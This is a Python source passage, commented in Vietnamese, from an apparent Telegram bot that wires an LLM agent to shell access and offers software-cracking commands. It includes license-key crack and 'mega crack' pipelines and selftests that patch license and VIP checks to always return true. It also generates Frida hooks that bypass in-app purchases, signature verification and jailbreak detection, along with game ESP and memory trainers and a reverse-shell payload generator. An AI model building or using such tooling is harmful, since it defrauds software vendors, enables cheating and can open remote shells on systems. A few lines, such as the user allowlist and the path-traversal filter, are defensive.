async def cmd_lccrack(message: Message, command: CommandObject) -> None:
    """Crack license key: S1 import → S2 bool → S3 gate → S4 chuỗi → S5 pinning →
    S6 symbol → S7 .strings → S8 antidebug → S9 chữ ký server → S10 gate surface → S11 xref."""
    path = await _need_file(message)
    if not path:
        return
    dry = "dry" in (command.args or "").lower()
    await launch(message.chat.id, message.from_user.id,
                 "🔑 LICENSE CRACK", "legacy",
                 {"op": "lccrack", "path": str(path), "dry_run": dry})


# ── /mega · MEGA CRACK ALL (3.1) ─────────────────────────────────────────────
@dp.message(Command("mega"))
async def cmd_mega(message: Message, command: CommandObject) -> None:
    """Một lệnh chạy HẾT 12 bước: unpack → ... → repack."""
    path = await _need_file(message)
    if not path:
        return
    args = (command.args or "").strip()
    parts = args.split()
    key_old = parts[0] if len(parts) > 0 else ""
    key_new = parts[1] if len(parts) > 1 else ""
    await launch(message.chat.id, message.from_user.id,
                 "💥 MEGA CRACK ALL", "legacy",
                 {"op": "mega", "path": str(path),
                  "old": key_old, "new": key_new})


dp.message.register(cmd_selfadd, Command("selfadd"))
dp.message.register(cmd_selfmods, Command("selfmods"))
dp.message.register(cmd_selfrm, Command("selfrm"))
dp.message.register(cmd_selfrestart, Command("selfrestart"))
dp.callback_query.register(cb_selfmod, F.data.startswith("selfmod:"))
dp.message.outer_middleware(UnknownCommandMiddleware())


# ═══════════════════════════════════════════════════════════════════════════════
# 29. HEALTH SERVER
# ═══════════════════════════════════════════════════════════════════════════════
def start_health_server() -> None:
    from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer

    class Handler(BaseHTTPRequestHandler):
        def do_GET(self) -> None:  # noqa: N802
            body = json.dumps({
                "status": "ok",
                "service": "v89-code-factory",
                "version": VERSION,
                "tasks_running": sum(1 for t in TASKS.values() if t.status == "running"),
                "llm_providers": len(get_providers()),
            }).encode()
            self.send_response(200)
            self.send_header("Content-Type", "application/json")
            self.send_header("Content-Length", str(len(body)))
            self.end_headers()
            self.wfile.write(body)

        def log_message(self, *args: Any) -> None:
            return

    # Chỉ bind 0.0.0.0 khi user CHỦ ĐỘNG set PORT (Render/Docker/Heroku cần).
    # Dev local: 127.0.0.1 — không lộ ra LAN.
    port = env_int("PORT", 8080)
    host = "0.0.0.0" if os.getenv("PORT") else "127.0.0.1"
    with contextlib.suppress(Exception):
        server = ThreadingHTTPServer((host, port), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        log.info("health server trên %s:%s", host, port)


# ═══════════════════════════════════════════════════════════════════════════════
# 30. BOOT
# ═══════════════════════════════════════════════════════════════════════════════
def bot_command_list() -> List[BotCommand]:
    """[AGENT-MODE] menu chỉ 5 lệnh hiện; các lệnh khác vẫn gõ tay được."""
    rows = [
        ("start", "Menu chính"),
        ("help", "Hướng dẫn"),
        ("cancel", "Dừng agent / huỷ pending"),
        ("clear", "Xoá lịch sử chat"),
        ("status", "Trạng thái agent"),
    ]
    return [BotCommand(command=c, description=d) for c, d in rows]


async def main() -> None:
    if not TELEGRAM_TOKEN:
        print("❌ Thiếu TELEGRAM_TOKEN trong .env", file=sys.stderr)
        raise SystemExit(1)
    # P0-4: ALLOWED_USERS trống = bot mở cho toàn bộ Telegram → RCE qua
    # /shell /agent /patch /selfadd. Bắt buộc set.
    if not ALLOWED_USERS:
        print(
            "❌ ALLOWED_USERS trống — bot sẽ phục vụ TOÀN BỘ Telegram → RCE qua "
            "/shell /agent /patch /selfadd.\n"
            "   Thêm vào .env: ALLOWED_USERS=<telegram_id_của_bạn>[,<id2>]\n"
            "   (rồi restart).",
            file=sys.stderr,
        )
        raise SystemExit(1)
    start_health_server()
    log.info("V89 CODE FACTORY %s khởi động", VERSION)
    log.info("LLM providers: %s", [p.name for p in get_providers()] or "CHƯA CẤU HÌNH")
    log.info("agent mode: %s · context limit: %s token · selfmod: %s · admin: %s",
             AGENT_MODE, CFG.context_token_limit,
             "on" if SELFMOD_ENABLED else "off", sorted(ADMIN_IDS) or "CHƯA ĐẶT")

    # mục 15: chống restart loop trước khi nạp module
    with contextlib.suppress(Exception):
        selfmod_boot_guard()
    loaded = load_selfmod(dp)
    if loaded:
        log.info("selfmod đã nạp: %s", ", ".join("/" + c for c in loaded))

    with contextlib.suppress(Exception):
        await bot.set_my_commands(bot_command_list())
    with contextlib.suppress(Exception):
        await bot.delete_webhook(drop_pending_updates=True)
    # tải FridaGadget nền, không block startup
    asyncio.create_task(ensure_frida_gadget())
    # 2.2 · P3-2: probe provider 1 lần lúc boot (GET /models — rẻ, không tốn
    # token completion) để /status có số thật ngay, không phải đoán.
    if get_providers():
        asyncio.create_task(probe_providers(force=True))
    # sau 25s poll ổn định → reset bộ đếm restart của boot-guard
    asyncio.create_task(selfmod_mark_boot_ok())
    try:
        await dp.start_polling(bot)
    finally:
        await close_http()


# ═══════════════════════════════════════════════════════════════════════════════
# 31. SELFTEST
# ═══════════════════════════════════════════════════════════════════════════════
def selftest(with_build: bool = False) -> int:
    ok = 0
    fail = 0

    def check(name: str, cond: bool, detail: str = "") -> None:
        nonlocal ok, fail
        if cond:
            ok += 1
            print(f"PASS  {name}" + (f"  [{detail}]" if detail else ""))
        else:
            fail += 1
            print(f"FAIL  {name}" + (f"  [{detail}]" if detail else ""))

    print(f"python={sys.version.split()[0]} lief={HAS_LIEF} capstone={HAS_CAPSTONE} keystone={HAS_KEYSTONE}")
    check("db init", DB_PATH.exists(), str(DB_PATH))
    check("workspace", BASE.exists(), str(BASE))
    check("providers", True, f"{len(get_providers())} key")

    obj = extract_json('rác {"a": 1, "b": {"c": [1,2]}} đuôi')
    check("extract_json", obj == {"a": 1, "b": {"c": [1, 2]}}, str(obj))
    check("extract_json fence", extract_json('```json\n{"final":"x"}\n```') == {"final": "x"})

    kb = build_keyboard("abc123", [[{"text": "A", "action": "text", "value": "hi"},
                                    {"text": "B", "action": "url", "value": "https://x.y"}]])
    check("keyboard build", len(kb.inline_keyboard) == 2, f"{len(kb.inline_keyboard)} rows")
    check("progress bar", "100%" in progress_bar(100) and "0%" in progress_bar(0), progress_bar(50))

    check("detect Mach-O", detect_format(b"\xcf\xfa\xed\xfe" + b"\x00" * 8) == "Mach-O 64")
    check("detect PE", detect_format(b"MZ" + b"\x00" * 8) == "PE/Windows")
    check("detect ELF", detect_format(b"\x7fELF" + b"\x00" * 8) == "ELF")

    sec = hunt_secrets(b"https://api.x.com/v1/login AIza" + b"A" * 35 + b" AKIAIOSFODNN7EXAMPLE")
    check("secret hunt", "url" in sec and "google_api_key" in sec, ", ".join(sec))

    check("template cpp", "CreateWindowExW" in TEMPLATE_CPP_OVERLAY)
    check("template lua", "ScreenGui" in TEMPLATE_LUA_ROBLOX)
    check("template cs", "ReadProcessMemory" in TEMPLATE_CS_TRAINER)

    # ── 4.1 ──
    check("rag backend", RAG_BACKEND in ("chromadb", "sqlite-vector"), RAG_BACKEND)
    uid_test = 424242
    rag_add(uid_test, "memory", ["v89 self test chunk về frida ssl bypass"],
            [{"source": "selftest"}])
    hits = rag_search(uid_test, "frida ssl bypass", k=2)
    check("rag roundtrip", bool(hits), f"{len(hits)} hit")
    with contextlib.suppress(Exception):
        db_exec("DELETE FROM rag_chunks WHERE user_id=?", (uid_test,))
    check("frida gen rc", "RCPurchases" in gen_revenuecat())
    check("frida gen time", "NSDate" in gen_time_bypass())
    check("frida gen full", "identifierForVendor" in gen_full_swiftui())
    check("frida gen json", "spoof" in gen_json_spoof("/api/verify"))
    check("mock server", "ThreadingHTTPServer" in gen_mock_server(9099))
    check("frida hook gen", "isPremium" in gen_frida_hook("com.x", "AppDelegate", "isPremium"))
    check("tool catalog", len(TOOL_SPECS) >= 27, f"{len(TOOL_SPECS)} tool")
    check("game framework", len(game_framework_files("TestGame", "esp")) >= 6)
    check("memory tool py", "ReadProcessMemory" in MEMORY_TOOL_PY and "proc" in MEMORY_TOOL_PY)
    check("revshell", "bash -i" in reverse_shell_payloads("1.2.3.4", 4444)["bash"])
    check("parse ports", parse_ports("22,80,100-102") == [22, 80, 100, 101, 102])
    check("migrate msg", "memory.db" in migrate_legacy_memory(None))
    import tempfile as _tf  # selftest có import cục bộ ở dưới → tránh shadow
    tmp_zip = Path(_tf.mkdtemp(prefix="v89_zip_"))
    (tmp_zip / "a").mkdir()
    (tmp_zip / "a" / "b.txt").write_text("x", "utf-8")
    pack = zip_tree(tmp_zip / "a", tmp_zip / "out.zip")
    check("zip_tree", pack.exists() and pack.stat().st_size > 0, human_bytes(pack.stat().st_size))
    shutil.rmtree(tmp_zip, ignore_errors=True)

    # ── 2.1 · mục 13: parser DSML / invoke / JSON ──
    act, how = parse_agent_action('{"thought":"x","tool":"run_shell","args":{"cmd":"id"}}')
    check("parse json action", act and act["tool"] == "run_shell" and how == "json", how)
    act, how = parse_agent_action(
        '<|DSML|invoke name="run_shell"><|DSML|parameter name="cmd">id</|DSML|parameter>'
        '</|DSML|invoke>')
    check("parse DSML invoke", bool(act) and act["tool"] == "run_shell"
          and str(act["args"].get("cmd")) == "id", how)
    act, how = parse_agent_action(
        '<invoke name="apk_scan"><parameter name="path">/tmp/a.apk</parameter></invoke>')
    check("parse XML invoke", bool(act) and act["args"].get("path") == "/tmp/a.apk", how)
    act, how = parse_agent_action(
        '<|tool_call_begin|>functions.run_shell<|tool_call_argument_begin|>'
        '{"cmd":"ls"}<|tool_call_end|>')
    check("parse tool_call raw", bool(act) and act["tool"] == "run_shell", how)
    act, how = parse_agent_action('<function_calls>{"final":"xong"}</function_calls>')
    check("parse final wrapped", bool(act) and act.get("final") == "xong", how)
    act, how = parse_agent_action("```xml\n<invoke name=\"strings\"><parameter name=\"path\">a</parameter></invoke>\n```")
    check("parse fenced xml", bool(act) and act["tool"] == "strings", how)
    act, how = parse_agent_action("xin chào, không có gì")
    check("parse garbage → None", act is None, repr(how))

    # ── mục 14: sliding window ──
    check("estimate tokens", estimate_tokens("hello world") > 0
          and estimate_tokens("字" * 100) > estimate_tokens("a" * 100))
    long_msgs = [{"role": "system", "content": "S" * 40}] + \
                [{"role": "user", "content": "x" * 800} for _ in range(30)]
    slid = slide_context(long_msgs, limit=500, keep=10)
    check("slide keeps system+10", len(slid) == 11 and slid[0]["role"] == "system",
          f"{len(long_msgs)} → {len(slid)}")
    check("slide no-op khi nhỏ", len(slide_context(long_msgs, limit=10 ** 7)) == len(long_msgs))

    # ── mục 15: validate module tự sinh ──
    good_mod = 'COMMAND = "ping"\n\nasync def handle(message, command):\n    await send_html(message.chat.id, "pong")\n'
    ok_mod, info_mod = validate_selfmod_source(good_mod)
    check("selfmod module hợp lệ", ok_mod, str(info_mod))
    bad_mod = 'async def handle(message, command):\n    pass\n'
    check("selfmod thiếu COMMAND bị chặn", validate_selfmod_source(bad_mod)[0] is False)
    check("selfmod execv bị chặn",
          validate_selfmod_source(good_mod + "\nimport os\nos.execv('x', ['y'])\n")[0] is False)

    # ── mục 16: đủ 3 role prompt ──
    check("multi-agent prompts", all(k in PLANNER_SYSTEM for k in ("plan", "success"))
          and "verdict" in REVIEWER_SYSTEM and "final" in AGENT_SYSTEM)

    # ── mục 17: ELF / PE / DEX / APK ──
    elf = bytearray(64)
    elf[0:4] = b"\x7fELF"
    elf[4], elf[5] = 2, 1
    struct.pack_into("<HH", elf, 16, 3, 183)   # DYN, AArch64
    struct.pack_into("<Q", elf, 24, 0x4000)
    check("ELF header", any("AArch64" in ln for ln in elf_info(bytes(elf))))
    pe = bytearray(0x200)
    pe[0:2] = b"MZ"
    struct.pack_into("<I", pe, 0x3C, 0x80)
    pe[0x80:0x84] = b"PE\x00\x00"
    struct.pack_into("<HHIIIHH", pe, 0x84, 0x8664, 2, 0, 0, 0, 0xF0, 0x22)
    struct.pack_into("<H", pe, 0x98, 0x20B)     # PE32+ optional magic
    struct.pack_into("<I", pe, 0x98 + 16, 0x1000)
    check("PE header", any("x86-64" in ln for ln in pe_info(bytes(pe))))
    dex = bytearray(112)
    dex[0:8] = b"dex\n035\x00"
    struct.pack_into("<III", dex, 32, 4096, 112, 0x12345678)
    struct.pack_into("<II", dex, 56, 500, 112)
    struct.pack_into("<II", dex, 64, 120, 0)
    struct.pack_into("<I", dex, 88, 900)
    struct.pack_into("<II", dex, 96, 42, 0)
    check("DEX header", any("version 035" in ln for ln in dex_info(bytes(dex))))
    check("detect DEX", detect_format(b"dex\n035\x00" + b"\x00" * 8) == "DEX")
    _tmpapk = Path(_tf.mkdtemp(prefix="v89_apk_")) / "t.apk"
    with zipfile.ZipFile(_tmpapk, "w") as _zf:
        _zf.writestr("AndroidManifest.xml", b"\x03\x00\x08\x00")
        _zf.writestr("classes.dex", bytes(dex))
        _zf.writestr("lib/arm64-v8a/libjiagu.so", bytes(elf))
        _zf.writestr("META-INF/CERT.RSA", b"\x30\x82")
    check("container kind APK", container_kind(_tmpapk) == "APK", container_kind(_tmpapk))
    _apk_report = apk_scan(_tmpapk)
    check("apk_scan", "360 Jiagu" in _apk_report and "arm64-v8a" in _apk_report)
    shutil.rmtree(_tmpapk.parent, ignore_errors=True)

    # ── mục 18: async toolbox ──
    check("run_in_thread là to_thread", "asyncio.to_thread" in inspect.getsource(run_in_thread))
    check("ash dùng create_subprocess_shell",
          "create_subprocess_shell" in inspect.getsource(ash))
    check("http client dùng chung", "httpx.AsyncClient" in inspect.getsource(http_client))

    # ── 2.2 · P3-1: prompt 1 nguồn + entrypoint không đập source ──
    check("AGENT_SYSTEM từ prompts.py", "RE-AGENT" in AGENT_SYSTEM and len(AGENT_SYSTEM) > 500,
          f"{len(AGENT_SYSTEM)} ký tự")
    check("chat prompt có nguồn", len(chat_system_prompt()) > 20, chat_system_prompt()[:40])
    _start = Path(__file__).with_name("start.py")
    if _start.exists():
        _start_src = _start.read_text("utf-8", errors="replace")
        check("start.py không regex đập source",
              "exec(" not in _start_src and "re.sub(" not in _start_src
              and "AGENT_SYSTEM" not in _start_src.replace("AGENT_SYSTEM / system chat", ""))
        check("start.py import bot như module", "import bot" in _start_src)
    else:
        check("start.py tồn tại", False, str(_start))
    check("UPLOADS persist", isinstance(UPLOADS, dict) and hasattr(UPLOADS, "_save"),
          type(UPLOADS).__name__)
    check("LAST_RESULT persist", isinstance(LAST_RESULT, dict) and hasattr(LAST_RESULT, "_save"),
          type(LAST_RESULT).__name__)

    # ── 2.2 · P3-2: /status dùng số thật ──
    class _Prov:
        name = "selftest"
        url = "https://api.example.com/v1/chat/completions"
        model = "m-test"
        key = "k"

    check("models_url từ chat/completions", models_url(_Prov()) == "https://api.example.com/v1/models")
    class _Prov2:
        url = "https://api.example.com/v1"
    check("models_url từ /v1", models_url(_Prov2()) == "https://api.example.com/v1/models")
    check("health chưa probe", "chưa kiểm tra" in provider_health_line("không tồn tại"))
    PROVIDER_HEALTH["_selftest"] = {"ok": True, "model": "m", "ms": 12,
                                    "models": ["m"], "code": 200, "err": "", "at": 0}
    check("health OK có 🟢", "🟢" in provider_health_line("_selftest"))
    PROVIDER_HEALTH["_selftest"] = {"ok": False, "code": 401, "ms": 5,
                                    "model": "m", "models": [], "err": "Unauthorized", "at": 0}
    check("health fail có 🔴 + mã", "🔴" in provider_health_line("_selftest")
          and "401" in provider_health_line("_selftest"))
    PROVIDER_HEALTH.pop("_selftest", None)
    _rep = status_report(424242)
    check("status_report dựng được", "trạng thái thật" in _rep and "Hạn mức" in _rep,
          f"{len(_rep)} ký tự")

    # ── 2.2 · P3-3: quota + cổng hủy ──
    _q_uid = 515151
    with contextlib.suppress(Exception):
        db_exec("DELETE FROM usage WHERE user_id=?", (_q_uid,))
    check("quota khởi đầu 0", quota_used(_q_uid) == 0)
    quota_add(_q_uid, "agent", 2)
    check("quota cộng dồn", quota_used(_q_uid) == 2, str(quota_used(_q_uid)))
    check("quota breakdown", dict(quota_breakdown(_q_uid)).get("agent") == 2)
    _dq_saved = DAILY_QUOTA
    globals()["DAILY_QUOTA"] = 3
    quota_add(_q_uid, "agent", 5)
    check("quota chặn khi hết hạn mức", "Hết hạn mức" in quota_block_reason(_q_uid, "agent"))
    globals()["DAILY_QUOTA"] = _dq_saved
    with contextlib.suppress(Exception):
        db_exec("DELETE FROM usage WHERE user_id=?", (_q_uid,))

    async def _cancel_probe() -> bool:
        ev = asyncio.Event()
        tok = _CANCEL_CTX.set(ev)
        try:
            async def slow():
                await asyncio.sleep(5)
                return "xong"

            async def stopper():
                await asyncio.sleep(0.15)
                ev.set()

            asyncio.create_task(stopper())
            try:
                await await_cancellable(slow())
                return False
            except TaskCancelled:
                return True
        finally:
            _CANCEL_CTX.reset(tok)

    check("cancel cắt được lúc đang chờ LLM", asyncio.run(_cancel_probe()))
    check("card có nút Hủy", any("t:cancel:" in b.callback_data
                                for row in Card(new_task(0, 0, "x", "doc", {})).keyboard().inline_keyboard
                                for b in row))

    tools = detect_toolchains()
    avail = [t.key for t in tools if t.cmd]
    check("toolchain detect", bool(avail), ", ".join(avail))

    # ── 2.3 · mục 1: rekit (Mach-O parser + patch an toàn + server key) ──
    if _rekit is None:
        check("rekit import", False, "thiếu rekit.py")
    else:
        def _mk_macho() -> bytes:
            cmd_seg = 72 + 80
            cmd_enc = 24
            sizeofcmds = cmd_seg + cmd_enc
            total = 0x4000
            b = bytearray(total)
            struct.pack_into("<IiiIIII", b, 0, _rekit.MH_MAGIC_64,
                             _rekit.CPU_TYPE_ARM64, 0, 2, 2, sizeofcmds, 0)
            p = 32
            struct.pack_into("<II", b, p, _rekit.LC_SEGMENT_64, cmd_seg)
            b[p + 8:p + 24] = b"__TEXT".ljust(16, b"\x00")
            struct.pack_into("<QQQQ", b, p + 24, 0x100000000, total, 0, total)
            struct.pack_into("<IIII", b, p + 56, 7, 5, 1, 0)
            q = p + 72
            b[q:q + 16] = b"__text".ljust(16, b"\x00")
            b[q + 16:q + 32] = b"__TEXT".ljust(16, b"\x00")
            struct.pack_into("<QQ", b, q + 32, 0x100001000, 0x100)
            struct.pack_into("<II", b, q + 48, 0x1000, 4)
            pe = 32 + cmd_seg
            struct.pack_into("<IIIIII", b, pe, _rekit.LC_ENCRYPTION_INFO_64,
                             cmd_enc, 0x1000, 0x100, 0, 0)
            b[0x1000:0x1008] = _rekit.ARM64_RET_FALSE
            b[0x1008:0x1010] = _rekit.ARM64_RET_FALSE
            return bytes(b)

        macho_bytes = _mk_macho()
        parsed = _rekit.parse_macho(macho_bytes)
        check("rekit parse Mach-O", bool(parsed) and len(parsed["slices"]) == 1)
        check("rekit vaddr→offset", _rekit.vaddr_to_offset(macho_bytes, 0x100001000) == 0x1000)
        check("rekit text range", _rekit.text_ranges(macho_bytes) == [(0x1000, 0x1100)],
              str(_rekit.text_ranges(macho_bytes)))
        tmpdir = Path(_tf.mkdtemp(prefix="v89_rekit_"))
        mf = tmpdir / "T.bin"
        mf.write_bytes(macho_bytes)
        bad = _rekit.safe_patch_file(mf, 0x1001, b"\x20\x00\x80\x52")
        check("rekit chặn offset lệch alignment",
              (not bad.get("ok")) and "chia hết 4" in (bad.get("error") or ""))
        mism = _rekit.safe_patch_file(mf, 0x1000, b"\x20\x00\x80\x52", expect=b"\xde\xad\xbe\xef")
        check("rekit chặn expect lệch + gợi ý",
              (not mism.get("ok")) and bool(mism.get("hint")))
        okp = _rekit.safe_patch_file(mf, 0x1000, b"\x20\x00\x80\x52",
                                     expect=b"\x00\x00\x80\x52")
        check("rekit patch đúng + backup",
              okp.get("ok") and Path(okp.get("backup") or "").exists())
        enc_bytes = bytearray(macho_bytes)
        struct.pack_into("<I", enc_bytes, 32 + 152 + 16, 1)
        check("rekit nhận FairPlay mã hoá", _rekit.is_encrypted(bytes(enc_bytes)))
        mf2 = tmpdir / "T2.bin"
        mf2.write_bytes(macho_bytes)
        pr = _rekit.patch_bool_returns(mf2)
        check("rekit patch bool returns", pr.get("ok") and pr.get("patched") == 2,
              str(pr.get("patched")))
        hook = _rekit.gen_serverkey_hook("tool_license")
        check("rekit hook pack",
              all(k in hook for k in ("dataTaskWithRequest", "SecKeyVerifySignature",
                                      "CC_SHA256", "identifierForVendor")))
        check("rekit udid guard uuid",
              "11111111-2222-3333-4444-555555555555" in _rekit.gen_udid_guard())
        check("rekit mock server", "ThreadingHTTPServer" in _rekit.gen_mock_license_server(9099))
        fake_ipa = tmpdir / "T.ipa"
        with zipfile.ZipFile(fake_ipa, "w") as zf:
            zf.writestr("Payload/T.app/T",
                        macho_bytes + b"\x00https://api.example.com/v2/device/register "
                                       b"identifierForVendor license_key")
            zf.writestr("Payload/T.app/Info.plist", b"<?xml version='1.0'?><plist/>")
        scan = _rekit.classify_server_key(fake_ipa, tmpdir / "scanwork")
        check("rekit classify server key",
              bool(scan.get("ok")) and scan.get("kind") in ("udid", "tool_license"),
              str(scan.get("kind")))
        check("rekit scan endpoints",
              any("api.example.com" in u for u in scan.get("endpoints", [])))
        sop = _rekit.serverkey_sop(fake_ipa, tmpdir / "sopwork")
        check("rekit serverkey SOP",
              bool(sop.get("ok")) and Path(sop["report"]).exists()
              and Path(sop["hook_js"]).exists() and Path(sop["artifacts_zip"]).exists())
        shutil.rmtree(tmpdir, ignore_errors=True)

    # ── 2.3 · mục 2: verifier + tự sửa tool lỗi + nhớ ngữ cảnh dài ──
    check("verifier prompt", "score" in VERIFIER_SYSTEM and "retry" in VERIFIER_SYSTEM)
    check("tool fail detect", _tool_failed("❌ không thấy file") and not _tool_failed("ok 123"))
    check("tool error hint",
          "list_files" in _tool_error_hint("run_shell", "❌ không tìm thấy file: /x", 1))
    check("tool hint chặn lặp", "BỊ CHẶN" in _tool_error_hint("run_shell", "❌ lỗi", 3))
    check("coerce score", _coerce_score("85/100") == 85 and _coerce_score(150) == 100
          and _coerce_score(None) == 0)
    _tr = ["NHIỆM VỤ: x"] + ["bước " + str(i) + " " + "x" * 400 for i in range(40)]
    _comp = _compact_transcript(_tr, 1500)
    check("compact transcript giảm token",
          len(_comp) < len(_tr) and _comp[0].startswith("NHIỆM VỤ")
          and any("BỘ NHỚ RÚT GỌN" in s for s in _comp),
          f"{len(_tr)} → {len(_comp)}")

    # ── 2.3 · mục 3: srcpatch zip đa ngôn ngữ ──
    if _srcpatch is None:
        check("srcpatch import", False, "thiếu srcpatch.py")
    else:
        check("srcpatch detect lang",
              _srcpatch.detect_language("a/b/Foo.m") == "objc"
              and _srcpatch.detect_language("x/y/z.py") == "python"
              and _srcpatch.detect_language("a/b/View.swift") == "swift")
        tdir = Path(_tf.mkdtemp(prefix="v89_srcpatch_"))
        src_zip = tdir / "proj.zip"
        c_src = ("int check_license(const char *k) {\n    if (!k) return 0;\n"
                 "    return is_valid(k);\n}\n")
        m_src = "@implementation Lic\n- (BOOL)isVip {\n    return NO;\n}\n@end\n"
        py_src = "def is_vip(user):\n    return user.get('vip', False)\n"
        sw_src = "struct License {\n    func isValid() -> Bool {\n        return false\n    }\n}\n"
        with zipfile.ZipFile(src_zip, "w") as zf:
            zf.writestr("src/main.c", c_src)
            zf.writestr("src/Lic.m", m_src)
            zf.writestr("src/lic.py", py_src)
            zf.writestr("src/View.swift", sw_src)
        st = _srcpatch.structure_summary(src_zip)
        check("srcpatch structure",
              "check_license" in st and "isVip" in st and "is_vip" in st and "isValid" in st)
        res_sp = _srcpatch.patch_zip(src_zip, [
            {"file": "src/lic.py", "find": "return user.get('vip', False)", "replace": "return True"},
            {"file": "src/Lic.m", "find": "return NO;", "replace": "return YES;"},
            {"file": "src/main.c", "find": "return is_valid(k);", "replace": "return 1;"},
        ], out_zip=tdir / "out.zip", backup_dir=tdir / "bk", diff_path=tdir / "out.diff")
        check("srcpatch patch 3 file",
              bool(res_sp.get("ok")) and len(res_sp["changed"]) == 3,
              str(len(res_sp.get("changed") or [])))
        check("srcpatch diff có nội dung", "return True" in (res_sp.get("diff") or ""))
        check("srcpatch backup tồn tại", (tdir / "bk" / "src" / "lic.py").exists())
        bad_sp = _srcpatch.patch_zip(src_zip, [
            {"file": "src/lic.py", "find": "def is_vip(user):", "replace": "def is_vip(user:"},
        ], out_zip=tdir / "bad.zip", backup_dir=tdir / "bk2", diff_path=tdir / "bad.diff")
        check("srcpatch rollback khi validate fail",
              (not bad_sp.get("ok"))
              and any("ROLLBACK" in (f.get("error") or "") for f in bad_sp.get("failed", [])))
        with zipfile.ZipFile(tdir / "bad.zip") as zf:
            same = zf.read("src/lic.py").decode("utf-8") == py_src
        check("srcpatch rollback giữ nguyên file", same)
        shutil.rmtree(tdir, ignore_errors=True)

    # ── 2.4 · VIP key crack kit ─────────────────────────────────────────────
    if _vip is not None:
        import tempfile as _tf

        vdir = Path(_tf.mkdtemp(prefix="v89_vip_"))
        try:
            from tools.selftest_vip import build_ipa as _build_ipa  # type: ignore
            vip_ipa = _build_ipa(vdir / "in")
            vres = _vip.classify_ipa(vip_ipa, vdir / "w")
            check("vip classify okay", bool(vres.get("ok")))
            check("vip phát hiện loại key",
                  vres.get("kind") in ("udid", "license", "jwt", "hmac", "keychain"),
                  str(vres.get("kind")))
            vk = vres.get("keys") or {}
            check("vip bóc key ứng viên", (vk.get("count") or 0) > 0, str(vk.get("count")))

            vun = _vip._unpack(vip_ipa, vdir / "un")
            vp = _vip.patch_bool_vip(Path(vun["binary"]), vdir / "p")
            check("vip patch bool return-false", bool(vp.get("ok")) and vp.get("count") == 3,
                  str(vp.get("count")))

            from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
            vkey = hashlib.sha256(b"v89").digest()
            viv = b"0123456789abcdef"
            vplain = b'{"vip": true, "plan": "lifetime"}'
            vpad = 16 - len(vplain) % 16
            enc = Cipher(algorithms.AES(vkey), modes.CBC(viv)).encryptor()
            vct = enc.update(vplain + bytes([vpad]) * vpad) + enc.finalize()
            vdec = _vip.decrypt_blob(vct, [vkey], [viv])
            check("vip decrypt AES-CBC", bool(vdec.get("ok")))
            check("vip decrypt plaintext nhận ra luôn",
                  bool(_vip.decrypt_blob(b'{"a": true}').get("ok")))

            check("vip JS hook cân ngoặc",
                  all(_vip.js_sanity(_vip.gen_full_hook("b", "", "")).get("ok")
                      for _ in range(1)))
            check("vip UDID rác chuẩn hoá",
                  _vip.normalize_udid("abc") == "11111111-2222-3333-4444-555555555555")
            vjs = _vip.gen_sig_hook("com.x")
            check("vip hook có SecKeyVerifySignature + CC_SHA256",
                  "SecKeyVerifySignature" in _vip.gen_full_hook("com.x", "", "")
                  and "CC_SHA256" in _vip.gen_crypto_hook("com.x"))
            vmock = _vip.gen_mock_server(19999, ["/v1/license"], "", "com.x", "license")
            check("vip mock server template hợp lệ",
                  "ThreadingHTTPServer" in vmock and "BASE_PAYLOAD" in vmock)
        except Exception as exc:  # noqa: BLE001
            check("vip selftest chạy được", False, str(exc)[:160])
        finally:
            shutil.rmtree(vdir, ignore_errors=True)

    # ── 2.5 · tool args sanitize (hàm từng bị gọi mà không định nghĩa) ──────
    _sa = _sanitize_tool_args({"path": "a/b.ipa", "n": 3, "flag": True})
    check("sanitize tool args", _sa.get("path") == "a/b.ipa" and _sa.get("n") == 3)
    _blocked = False
    try:
        _sanitize_tool_args({"path": "../../etc/passwd"})
    except V89Error:
        _blocked = True
    check("sanitize chặn path ..", _blocked)
    check("sanitize chuỗi dài cắt 8000",
          len(_sanitize_tool_args({"x": "a" * 20000})["x"]) == 8000)

    # ── 2.5 · smart router / auto crack / deep analyzer ─────────────────────
    if _smart is None:
        check("smartrouter import", False, "thiếu smartrouter.py")
    else:
        _sst = _smart.selftest()
        check("router selftest", bool(_sst.get("ok")),
              f"{_sst.get('pass')}/{_sst.get('total')}")
        _d1 = _smart.route("crack file ipa này đi", has_file=True, file_name="T.ipa")
        check("router crack → autocrack",
              _d1["intent"] == "autocrack" and _d1["kind"] == "legacy", _d1["intent"])
        check("router key vip", _smart.route("lấy key vip", has_file=True)["intent"] == "keyvip")
        check("router phân tích sâu",
              _smart.route("phân tích sâu app này", has_file=True)["intent"] == "deeppy")
        _d3 = _smart.route("crack file ipa này đi", has_file=False)
        check("router thiếu file → hỏi 1 câu",
              bool(_d3.get("question")) and "file" in _d3["missing"])
        check("router fallback agent", _smart.route("hôm nay trời đẹp nhỉ")["intent"] == "agent")
        _pp = _smart.extract_params(
            "phân tích App.ipa udid 3F2504E0-4F89-11D3-9A0C-0305E82C3301 offset 0x100004A20")
        check("router bóc tham số",
              _pp.get("file") == "App.ipa" and bool(_pp.get("udid"))
              and _pp.get("offset") == "0x100004A20", str(_pp)[:80])
        check("router hiểu tiếng Trung",
              _smart.route("帮我破解这个 ipa", has_file=True, file_name="T.ipa")["intent"] == "autocrack")
        check("router catalog có nhóm crack", "AUTO" in _smart.catalog_md().upper()
              or "CRACK" in _smart.catalog_md().upper())

    # ── 3.0 · CHAT-ONLY: lệnh nào cũng có đường nói tự nhiên ────────────────
    if _smart is not None:
        _chat_cases = [
            ("làm cho tôi cái web bán hàng", "project"),
            ("viết giúp tôi tool check license", "code"),
            ("làm esp cho game PUBG Mobile", "game"),
            ("soi cái ipa này bằng u2", "u2"),
            ("bóc metadata unity", "u2unity"),
            ("hook swift trong app này", "u2swift"),
            ("check hermes bundle", "u2hermes"),
            ("quét xref string native", "u2native"),
            ("hủy task đi", "cancel"),
            ("xóa hội thoại", "clear"),
            ("bypass jailbreak detect", "u1anti"),
            ("crack app flutter này, tìm license", "u2flutter"),
            ("soi app unity này", "u2unity"),
            ("crack app hermes này", "u2hermes"),
            ("app này viết bằng gì", "u2"),
        ]
        _bad = []
        for _q, _want in _chat_cases:
            _got = _smart.route(_q, has_file=True, file_path="/tmp/T.ipa")["intent"]
            if _got != _want:
                _bad.append(f"{_q}→{_got}(want {_want})")
        check("chat-only: câu tự do → đúng intent", not _bad, "; ".join(_bad)[:220])
        # phủ lệnh: mọi Command trong bot phải có intent hoặc được dispatch
        _cmds = set()
